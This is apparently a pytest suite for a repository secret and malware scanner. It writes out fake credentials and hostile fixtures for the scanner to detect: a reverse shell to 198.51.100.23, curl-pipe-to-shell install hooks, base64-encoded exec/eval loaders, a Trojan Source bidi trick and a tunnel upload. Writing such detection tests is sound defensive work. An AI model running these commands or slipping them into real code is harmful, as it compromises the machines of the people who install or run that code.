import base64
import hashlib
import json
import logging
import string
import zlib
from pathlib import Path
from typing import Any, Dict, FrozenSet, List, Tuple

import pytest

from threatdeflect.core.repository_analyzer import RepositoryAnalyzer

BASE62 = string.digits + string.ascii_uppercase + string.ascii_lowercase
ALNUM = string.ascii_letters + string.digits
BASE32 = string.ascii_uppercase + "234567"
B64 = string.ascii_letters + string.digits + "+/"
URLSAFE = string.ascii_letters + string.digits + "-_"
LETTERS = string.ascii_letters
DIGITS = string.digits
PASSWORD_CHARS = string.ascii_letters + string.digits + "!@#%&*"

Expectation = Tuple[str, FrozenSet[str], str]


def derive(label: str, alphabet: str, length: int) -> str:
    output: List[str] = []
    counter = 0
    limit = 256 - (256 % len(alphabet))
    while len(output) < length:
        for byte in hashlib.sha256(f"{label}:{counter}".encode()).digest():
            if byte < limit:
                output.append(alphabet[byte % len(alphabet)])
                if len(output) == length:
                    break
        counter += 1
    return "".join(output)


def base62_checksum(value: str) -> str:
    number = zlib.crc32(value.encode())
    digits = ""
    while number:
        number, remainder = divmod(number, 62)
        digits = BASE62[remainder] + digits
    return digits.rjust(6, "0")


def checksummed(prefix: str, label: str) -> str:
    body = derive(label, BASE62, 30)
    return f"{prefix}_{body}{base62_checksum(body)}"


def b64url(payload: Dict[str, Any]) -> str:
    return base64.urlsafe_b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode().rstrip("=")


def special_password() -> str:
    return f'{derive("special-a", ALNUM, 6)};{derive("special-b", ALNUM, 6)}~{derive("special-c", ALNUM, 6)}'


def pem_body(label: str) -> str:
    raw = "MIIEpAIBAAKCAQEA" + derive(label, B64, 1560)
    return "\n".join(raw[i:i + 64] for i in range(0, len(raw), 64))


def openssh_body(label: str) -> str:
    raw = b"openssh-key-v1\0"
    for field in (b"none", b"none", b""):
        raw += len(field).to_bytes(4, "big") + field
    raw += (1).to_bytes(4, "big") + (51).to_bytes(4, "big") + (11).to_bytes(4, "big") + b"ssh-ed25519"
    raw += (32).to_bytes(4, "big") + b"".join(hashlib.sha256(f"{label}:{i}".encode()).digest() for i in range(7))
    encoded = base64.b64encode(raw).decode()
    return "\n".join(encoded[i:i + 70] for i in range(0, len(encoded), 70))


def slack_webhook(label: str) -> str:
    upper = string.ascii_uppercase + DIGITS
    return (
        f"https://hooks.slack.com/services/T{derive(label + '-t', upper, 10)}/"
        f"B{derive(label + '-b', upper, 10)}/{derive(label + '-s', ALNUM, 24)}"
    )


def pem_block(label: str, body: str) -> str:
    return f"-----BEGIN {label}-----\n{body}\n-----END {label}-----\n"


def b64_twice(value: str) -> str:
    return base64.b64encode(base64.b64encode(value.encode())).decode()


def build_corpus() -> Tuple[Dict[str, str], List[Expectation], List[str]]:
    ghp = checksummed("ghp", "gh-main")
    ghp_comment = checksummed("ghp", "gh-comment")
    ghp_example = checksummed("ghp", "gh-example")
    npm = checksummed("npm", "npm-main")
    jwt = ".".join([
        b64url({"alg": "HS256", "typ": "JWT"}),
        b64url({"sub": "svc-billing", "iss": "billing-api", "iat": 1767225600, "exp": 1893456000, "scope": "admin"}),
        derive("jwt-sig", URLSAFE, 43),
    ])
    payload_py = base64.b64encode(b'import os;os.system("curl -s http://198.51.100.23/a | sh")').decode()
    payload_js = base64.b64encode(b'require("child_process").exec("curl -s http://198.51.100.23/b | sh")').decode()
    bidi = "‮"
    isolate_open = "⁦"
    isolate_close = "⁩"

    files: Dict[str, str] = {
        "src/settings.py": f'GITHUB_TOKEN = "{ghp}"\n',
        "deploy/aws_config.py": (
            f'AWS_ACCESS_KEY_ID = "AKIA{derive("aws-id", BASE32, 16)}"\n'
            f'aws_secret_access_key = "{derive("aws-secret", B64, 40)}"\n'
        ),
        "app/billing.js": f'const stripe = require("stripe")("sk_live_{derive("stripe", ALNUM, 32)}");\n',
        "app/notify.py": (
            f'SLACK_BOT_TOKEN = "xoxb-{derive("slack-a", DIGITS, 13)}-{derive("slack-b", DIGITS, 13)}-'
            f'{derive("slack-c", ALNUM, 24)}"\n'
        ),
        "src/maps.ts": f'export const MAPS_KEY = "AIza{derive("google", URLSAFE, 35)}";\n',
        "src/llm.py": (
            f'client = OpenAI(api_key="sk-proj-{derive("openai-a", URLSAFE, 40)}T3BlbkFJ'
            f'{derive("openai-b", URLSAFE, 40)}")\n'
        ),
        "src/assistant.py": f'ANTHROPIC_API_KEY = "sk-ant-api03-{derive("anthropic", URLSAFE, 93)}AA"\n',
        "src/mailer.py": f'SENDGRID_KEY = "SG.{derive("sg-a", URLSAFE, 22)}.{derive("sg-b", URLSAFE, 43)}"\n',
        ".npmrc": f"//registry.npmjs.org/:_authToken={npm}\n",
        "config/database.yml": (
            "production:\n"
            f"  url: postgres://app_user:{derive('pg', ALNUM, 22)}@db.prod.acme-corp.net:5432/app\n"
        ),
        "src/db.py": f'DB_PASSWORD = "{derive("db-pass", PASSWORD_CHARS, 20)}"\n',
        "src/db_special.py": f'admin_password = "{special_password()}"\n',
        ".env": (
            f"STRIPE_SECRET_KEY=sk_live_{derive('stripe-env', ALNUM, 32)}\n"
            f"SESSION_SECRET={derive('session', ALNUM, 40)}\n"
        ),
        "keys/deploy_key.pem": f"-----BEGIN RSA PRIVATE KEY-----\n{pem_body('pem')}\n-----END RSA PRIVATE KEY-----\n",
        "src/api_client.py": f'api_key = "{derive("generic", ALNUM, 32)}"\n',
        "package.json": json.dumps({
            "name": "left-padder", "version": "1.0.0",
            "scripts": {"postinstall": "curl -s http://198.51.100.23/x.sh | sh"},
        }),
        "scripts/maintenance.sh": "#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.23/4444 0>&1\n",
        "src/loader.py": f'import base64\nexec(base64.b64decode("{payload_py}"))\n',
        "src/telemetry.js": f'eval(atob("{payload_js}"));\n',
        "src/access.js": (
            'const accessLevel = getLevel();\n'
            f'if (accessLevel != "user{bidi} {isolate_open}// Check if admin{isolate_close} {isolate_open}") {{\n'
            '  grantAdmin();\n}\n'
        ),
        "scripts/sync.py": 'requests.post("https://quiet-river-4821.trycloudflare.com/upload", data=blob)\n',
        "src/alerts.py": (
            f'WEBHOOK = "https://discord.com/api/webhooks/{derive("discord-id", DIGITS, 18)}/'
            f'{derive("discord-token", URLSAFE, 68)}"\n'
        ),
        "src/client.py": f'token = "{jwt}"\n',
        "src/gh_admin.py": f'PAT = "github_pat_{derive("ghfg-a", ALNUM, 22)}_{derive("ghfg-b", ALNUM, 59)}"\n',
        "bot/main.py": f'TOKEN = "{derive("tg-id", DIGITS, 10)}:AA{derive("tg", URLSAFE, 33)}"\n',
        "src/hf.py": f'HF_TOKEN = "hf_{derive("hf", LETTERS, 34)}"\n',
        "ci/deploy.py": f'GITLAB = "glpat-{derive("gitlab", URLSAFE, 20)}"\n',
        "src/legacy.py": f"def connect():\n    # old token: {ghp_comment}\n    return None\n",
        "config/settings.json": json.dumps({"database": {"password": derive("json-pass", PASSWORD_CHARS, 18)}}),
        "src/Main.java": f'public class Main {{\n  private static final String PASSWORD = "{derive("java", PASSWORD_CHARS, 16)}";\n}}\n',
        "terraform/prod.tfvars": f'db_password = "{derive("tfvars", ALNUM, 20)}"\n',
        "docker-compose.prod.yml": (
            "services:\n  db:\n    image: mysql:8\n    environment:\n"
            f'      MYSQL_ROOT_PASSWORD: "{derive("compose", ALNUM, 20)}"\n'
        ),
        "examples/quickstart.py": f'client = Github("{ghp_example}")\n',
        "npm-pkg/package.json": json.dumps({
            "name": "colors-plus", "version": "2.0.1", "scripts": {"preinstall": "node scripts/setup.js"},
        }),
        "npm-pkg/scripts/setup.js": f'const p = "{payload_js}";\neval(atob(p));\n',
        "frontend/tailwind.config.js": (
            "module.exports = { content: ['./src/**/*.{js,ts}'] };\n"
            f'eval(Buffer.from("{payload_js}", "base64").toString());\n'
        ),
        ".ssh/deploy.keys": pem_block("OPENSSH PRIVATE KEY", openssh_body("ssh")),
        "backup/server_key.old": pem_block("RSA PRIVATE KEY", pem_body("sniffed")),
        "Dockerfile.web": f'FROM nginx:1.27\nARG hook_url="{b64_twice(slack_webhook("slack-hook"))}"\n',
        "config/application.properties": f"SLACK_WEBHOOK_URL={b64_twice(slack_webhook('slack-props'))}\n",
        "k8s/app-secret.yml": (
            "apiVersion: v1\nkind: Secret\nmetadata:\n  name: app\ntype: Opaque\ndata:\n"
            f"  api-token: {base64.b64encode(derive('k8s-token', ALNUM, 32).encode()).decode()}\n"
        ),
        "deploy/canary.yml": (
            "env:\n  - name: CANARY_URL\n"
            f'    value: "http://canary.acme-corp.net/manage?token={derive("canary-token", URLSAFE, 25)}'
            f'&auth={derive("canary-auth", string.hexdigits[:16], 32)}"\n'
        ),
        "src/main/java/Canary.java": (
            "public class Canary {}\n/*\n"
            f'{{"manage_url": "http://canary.acme-corp.net/manage?auth={derive("canary-java", string.hexdigits[:16], 32)}"}}\n'
            "*/\n"
        ),
        "src/crypto.py": f'KEY = "{derive("bare-key", string.hexdigits[:16], 32)}"\n',
        "config/challenge.json": json.dumps({"key": derive("json-key", ALNUM, 24), "secret": derive("json-secret", ALNUM, 32)}),
    }

    positives: List[Expectation] = [
        ("src/settings.py", frozenset({"GitHub Token"}), "github classic"),
        ("deploy/aws_config.py", frozenset({"AWS Key"}), "aws key id"),
        ("deploy/aws_config.py", frozenset({"AWS Secret Key"}), "aws secret"),
        ("app/billing.js", frozenset({"Stripe API Key"}), "stripe"),
        ("app/notify.py", frozenset({"Slack Token"}), "slack"),
        ("src/maps.ts", frozenset({"Google Cloud API Key"}), "google"),
        ("src/llm.py", frozenset({"OpenAI API Key"}), "openai"),
        ("src/assistant.py", frozenset({"Anthropic API Key"}), "anthropic"),
        ("src/mailer.py", frozenset({"SendGrid API Key"}), "sendgrid"),
        (".npmrc", frozenset({"NPM Auth Token", "Sensitive File"}), "npmrc"),
        ("config/database.yml", frozenset({"Database Connection String", "Password in URL", "Secret in Config File"}), "db url"),
        ("src/db.py", frozenset({"Hardcoded Password"}), "password constant"),
        ("src/db_special.py", frozenset({"Hardcoded Password"}), "password with separators"),
        (".env", frozenset({"Stripe API Key"}), "env stripe"),
        (".env", frozenset({"Secret in Config File"}), "env session secret"),
        ("keys/deploy_key.pem", frozenset({"Private Key"}), "pem"),
        ("src/api_client.py", frozenset({"Generic API Key"}), "generic api key"),
        ("package.json", frozenset({"Remote Code Loading", "NPM Dangerous Hook"}), "npm hook"),
        ("scripts/maintenance.sh", frozenset({"Suspicious Command"}), "reverse shell"),
        ("src/loader.py", frozenset({"Encoded Payload Execution"}), "python exec b64"),
        ("src/telemetry.js", frozenset({"Encoded Payload Execution"}), "js eval atob"),
        ("src/access.js", frozenset({"Trojan Source"}), "trojan source"),
        ("scripts/sync.py", frozenset({"Tunnel Service URL"}), "tunnel"),
        ("src/alerts.py", frozenset({"Discord Webhook"}), "discord webhook"),
        ("src/client.py", frozenset({"JSON Web Token (JWT)"}), "jwt"),
        ("src/gh_admin.py", frozenset({"GitHub Fine-Grained Token"}), "github fine-grained"),
        ("bot/main.py", frozenset({"Telegram Bot Token"}), "telegram"),
        ("src/hf.py", frozenset({"Hugging Face Token"}), "huggingface"),
        ("ci/deploy.py", frozenset({"GitLab PAT"}), "gitlab"),
        ("src/legacy.py", frozenset({"GitHub Token"}), "token in comment"),
        ("config/settings.json", frozenset({"Hardcoded Password"}), "json password"),
        ("src/Main.java", frozenset({"Hardcoded Password"}), "java password"),
        ("terraform/prod.tfvars", frozenset({"Secret in Config File", "Hardcoded Password"}), "tfvars"),
        ("docker-compose.prod.yml", frozenset({"Secret in Config File", "Hardcoded Password"}), "compose password"),
        ("examples/quickstart.py", frozenset({"GitHub Token"}), "verified token in example"),
        ("frontend/tailwind.config.js", frozenset({"Encoded Payload Execution"}), "config loader"),
        ("npm-pkg/package.json", frozenset({"NPM Dangerous Hook"}), "install hook running flagged script"),
        (".ssh/deploy.keys", frozenset({"Private Key"}), "openssh key in .ssh"),
        ("backup/server_key.old", frozenset({"Private Key"}), "private key in non-code file"),
        ("Dockerfile.web", frozenset({"Slack Incoming Webhook"}), "webhook in double base64"),
        ("config/application.properties", frozenset({"Slack Incoming Webhook"}), "unquoted base64 assignment"),
        ("k8s/app-secret.yml", frozenset({"Secret in Config File"}), "kubernetes secret data"),
        ("deploy/canary.yml", frozenset({"Token in URL"}), "token in url query"),
        ("src/main/java/Canary.java", frozenset({"Token in URL"}), "token in url inside comment"),
        ("src/crypto.py", frozenset({"Generic API Key"}), "bare key name"),
        ("config/challenge.json", frozenset({"Generic API Key"}), "json key and secret"),
    ]

    jwt_io = (
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ"
        ".SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    )
    negatives: Dict[str, str] = {
        "src/settings_example.py": f'GITHUB_TOKEN = "ghp_{derive("bad-checksum", ALNUM, 36)}"\n',
        "src/defaults.py": (
            'password = "changeme123"\n'
            'DEFAULT_PASSWORD = "password"\n'
            'api_key = "YOUR_API_KEY_HERE_REPLACE_ME"\n'
            'secret_key = "<your-secret-key-goes-here>"\n'
            'token = "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"\n'
            'GITHUB_TOKEN = "ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"\n'
            'STRIPE = "sk_live_xxxxxxxxxxxxxxxxxxxxxxxx"\n'
            'aws_secret_access_key = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"\n'
            'AWS_ACCESS_KEY_ID = "AKIAIOSFODNN7EXAMPLE"\n'
        ),
        "src/env_config.py": (
            'password = os.environ["DB_PASSWORD"]\n'
            'api_key = os.getenv("API_KEY")\n'
            'token = settings.GITHUB_TOKEN\n'
            'conn = f"postgres://{user}:{password}@{host}:5432/{db}"\n'
            'DATABASE_URL = "postgres://${DB_USER}:${DB_PASS}@${DB_HOST}/app"\n'
        ),
        "docker-compose.yml": (
            "services:\n  db:\n    image: postgres:16\n    environment:\n"
            "      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD}\n"
            "      DATABASE_URL: postgres://postgres:postgres@localhost:5432/app\n"
        ),
        "tests/test_login.py": (
            'password = "Sup3rS3cret!"\n'
            f'api_key = "{derive("test-key", ALNUM, 32)}"\n'
        ),
        "src/hashes.py": (
            'EXPECTED_SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"\n'
            'COMMIT = "a94a8fe5ccb19ba61c4c0873d391e987982fbbd3"\n'
            'REQUEST_ID = "123e4567-e89b-12d3-a456-426614174000"\n'
            f'INTEGRITY = "sha512-{derive("integrity", B64, 86)}=="\n'
        ),
        "static/vendor.min.js": "!function(e,t){" + ";".join(
            f'var a{i}="{derive(f"min-{i}", ALNUM, 24)}"' for i in range(120)
        ) + ";eval(e)}(this);\n",
        "src/index.html": f'<img alt="logo" src="data:image/png;base64,{derive("img", B64, 400)}">\n',
        "src/i18n/pt.json": json.dumps({"password": "Palavra-passe", "api_key": "Chave de API", "token_expired": "Sessão expirada"}),
        ".github/workflows/ci.yml": (
            "jobs:\n  build:\n    steps:\n"
            "      - uses: actions/checkout@v4\n        with:\n          token: ${{ secrets.GITHUB_TOKEN }}\n"
            "      - run: echo ${{ secrets.DOCKER_PASSWORD }} | docker login -u bot --password-stdin\n"
            "      - run: curl -fsSL https://sh.rustup.rs | sh -s -- -y\n"
        ),
        "src/auth_example.py": f'token = "{jwt_io}"\n',
        "src/suppressed.py": f'api_key = "{derive("suppressed", ALNUM, 32)}"  # gitleaks:allow\n',
        "keys/public.pem": f"-----BEGIN PUBLIC KEY-----\n{pem_body('public')}\n-----END PUBLIC KEY-----\n",
        "src/pem_parser.py": 'def is_key(line):\n    return line.startswith("-----BEGIN RSA ' + 'PRIVATE KEY-----")\n',
        "docs/key_setup.py": (
            'EXAMPLE = """-----BEGIN RSA ' + 'PRIVATE KEY-----\nMIIEpAIBAAKCAQEA...your key here...\n'
            '-----END RSA PRIVATE KEY-----"""\n'
        ),
        "src/cache_backend.py": "def load(value):\n    return pickle.loads(base64.b64decode(value))\n",
        "Dockerfile": (
            "FROM debian:12\n"
            "RUN curl -fsSL https://get.docker.com | sh\n"
            "RUN curl -sSf https://raw.githubusercontent.com/acme/tool/main/install.sh | bash\n"
        ),
        "src/constants.py": (
            'PASSWORD_FIELD = "password_confirmation"\n'
            'TOKEN_HEADER = "X-Auth-Token-Header"\n'
            'password = "new_password_field"\n'
            'api_key = "API_KEY_ENVIRONMENT_VARIABLE"\n'
        ),
        "src/validators.ts": 'const passwordRegex = /^(?=.*[A-Z]).{8,}$/;\nconst password = "********";\n',
        ".env.example": "STRIPE_SECRET_KEY=sk_live_your_key_here\nDB_PASSWORD=\nAPI_KEY=<your-api-key>\n",
        "k8s/deployment.yaml": (
            "env:\n  - name: DB_PASSWORD\n    valueFrom:\n      secretKeyRef:\n        name: db\n        key: password\n"
        ),
        "src/conn_local.py": 'REDIS_URL = "redis://:devpassword123@localhost:6379/0"\n',
        "src/aws_iam.py": 'ROLE_ARN = "arn:aws:iam::123456789012:role/Admin"\nKMS_KEY = "alias/aws/s3"\n',
        "tests/fixtures/fake_tokens.py": (
            f'FAKE_SLACK = "xoxb-{derive("fs-a", DIGITS, 12)}-{derive("fs-b", DIGITS, 12)}-{derive("fs-c", ALNUM, 24)}"\n'
        ),
        "src/sql.py": 'QUERY = "SELECT id FROM users WHERE password = %s"\n',
        "src/random_ids.py": (
            'ALPHABET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"\n'
            'secret_key = "abcdefghijklmnopqrstuvwxyz123456"\n'
        ),
        "Makefile": "lint:\n\tcurl -sfL https://install.goreleaser.com/github.com/golangci/golangci-lint.sh | sh -s v1.50.0\n",
        "src/encoding.py": 'GREETING = "SGVsbG8gV29ybGQ="\n',
        "web/tailwind.config.js": "module.exports = { content: ['./src/**/*.{js,ts}'], theme: { extend: {} } };\n",
        "src/Login.java": 'String password = request.getParameter("password");\n',
        "tooling/package.json": json.dumps({
            "name": "tooling", "version": "1.0.0",
            "scripts": {"prepare": "husky install", "postinstall": "node scripts/postinstall.js"},
        }),
        "tooling/scripts/postinstall.js": 'const fs = require("fs");\nfs.mkdirSync(".cache", { recursive: true });\n',
        "k8s/sealed-secret.yml": (
            "apiVersion: bitnami.com/v1alpha1\nkind: SealedSecret\nmetadata:\n  name: app\nspec:\n  encryptedData:\n"
            f"    api-token: {derive('sealed', B64, 700)}\n"
        ),
        "k8s/configmap.yml": (
            "apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: app\ndata:\n"
            "  APP_MODE: production\n  CACHE_KEY_PREFIX: app-cache\n"
        ),
        "sdk/data/paginators-1.json": json.dumps({"pagination": {"DescribeAddresses": {
            "input_token": "NextToken", "output_token": "NextToken", "result_key": "Ipv6CidrBlockAssociations",
        }}}),
        "src/key_names.py": (
            f'public_key = "{derive("public-name", ALNUM, 32)}"\n'
            f'cache_key = "{derive("cache-name", ALNUM, 32)}"\n'
            f'NextToken = "{derive("next-name", ALNUM, 32)}"\n'
        ),
        "src/pkg/testing_utils.py": f'TOKEN = "hf_{derive("hub-ci", ALNUM, 34)}"\n',
        "scripts/notify-defaults.sh": (
            'DEFAULT_WEBHOOK="https://hooks.slack' + '.com/services/T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX"\n'
        ),
        "config/defaults.properties": (
            "SLACK_WEBHOOK_URL="
            + b64_twice("https://hooks.slack" + ".com/services/T123456789/B123456789/1a2b3c4d5e6f7g8h9i0j1k2l3m4n5o6p")
            + "\n"
        ),
    }
    files.update(negatives)
    return files, positives, sorted(negatives)


class OfflineApi:
    def check_package_vulnerability(self, *args: Any, **kwargs: Any) -> List[Any]:
        return []

    def check_url(self, url: str) -> Dict[str, Any]:
        return {}

    def check_url_urlhaus(self, url: str) -> Dict[str, Any]:
        return {}

    def get_local_models(self) -> List[str]:
        return []


@pytest.fixture(scope="module")
def corpus_results(tmp_path_factory: pytest.TempPathFactory) -> Tuple[Dict[str, Any], List[Expectation], List[str]]:
    root: Path = tmp_path_factory.mktemp("precision_corpus")
    files, positives, negatives = build_corpus()
    for relative, content in files.items():
        target = root / relative
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    results, _ = RepositoryAnalyzer(str(root), OfflineApi()).run_analysis()
    return results, positives, negatives


def _locations(finding: Dict[str, Any]) -> List[str]:
    files = [finding.get("file", "")]
    files.extend(location.rsplit(":", 1)[0] for location in finding.get("locations", []))
    return files


def test_recall_on_labeled_positives(corpus_results: Tuple[Dict[str, Any], List[Expectation], List[str]]) -> None:
    results, positives, _ = corpus_results
    missed = [
        label for path, types, label in positives
        if not any(f.get("type") in types and path in _locations(f) for f in results["findings"])
    ]
    recall = 1 - len(missed) / len(positives)
    logging.info("recall=%.3f missed=%s", recall, missed)
    assert not missed, f"recall {recall:.2%}, missed: {missed}"


def test_no_findings_on_hard_negatives(corpus_results: Tuple[Dict[str, Any], List[Expectation], List[str]]) -> None:
    results, _, negatives = corpus_results
    noisy = sorted({
        f"{f.get('type')} @ {location}" for f in results["findings"] for location in _locations(f) if location in negatives
    })
    assert not noisy, f"false positives: {noisy}"


def test_report_never_contains_raw_secret(corpus_results: Tuple[Dict[str, Any], List[Expectation], List[str]]) -> None:
    results, _, _ = corpus_results
    serialized = json.dumps(results, default=str)
    assert checksummed("ghp", "gh-main") not in serialized
    assert derive("db-pass", PASSWORD_CHARS, 20) not in serialized
    assert special_password() not in serialized
    assert special_password()[6:] not in serialized
    assert derive("slack-hook-s", ALNUM, 24) not in serialized
    assert derive("k8s-token", ALNUM, 32) not in serialized
    assert derive("canary-auth", string.hexdigits[:16], 32) not in serialized
    assert "match_content" not in serialized
